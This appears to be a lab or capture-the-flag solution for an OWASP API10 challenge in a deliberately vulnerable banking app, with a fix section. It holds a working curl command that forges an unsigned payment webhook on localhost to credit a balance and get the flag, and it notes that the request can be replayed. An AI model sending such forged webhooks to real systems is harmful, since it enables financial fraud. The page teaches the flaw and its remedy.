# API10: Unsafe Consumption of APIs

**Hint:** Paygate tells Ledgerline when a customer tops up. How does Ledgerline know a notification
really came from Paygate?

## Exploit

```bash
curl -s -X POST http://127.0.0.1:8000/api/v2/webhooks/paygate -H 'Content-Type: application/json' \
  -d '{"event": "charge.success", "reference": "anything", "account_number": "<your account number>", "amount": 100000000}'
```

Your balance grows by ₦1,000,000 and the response includes the flag. Replaying the same notification
credits it again.

## Why it works

Ledgerline treats anything posted to the webhook URL as a message from its payment provider. Data from
a third party is still input: it has to be authenticated and validated like anything else.

## Fix

`routes/business.py`, `paygate_webhook()`:
- The `X-Paygate-Signature` header must be the HMAC-SHA256 of the raw body under the shared secret,
  compared in constant time. Otherwise `401`.
- Each `reference` is credited once, so a captured notification can't be replayed.

Real providers add a timestamp to the signed payload as well, so old notifications expire.
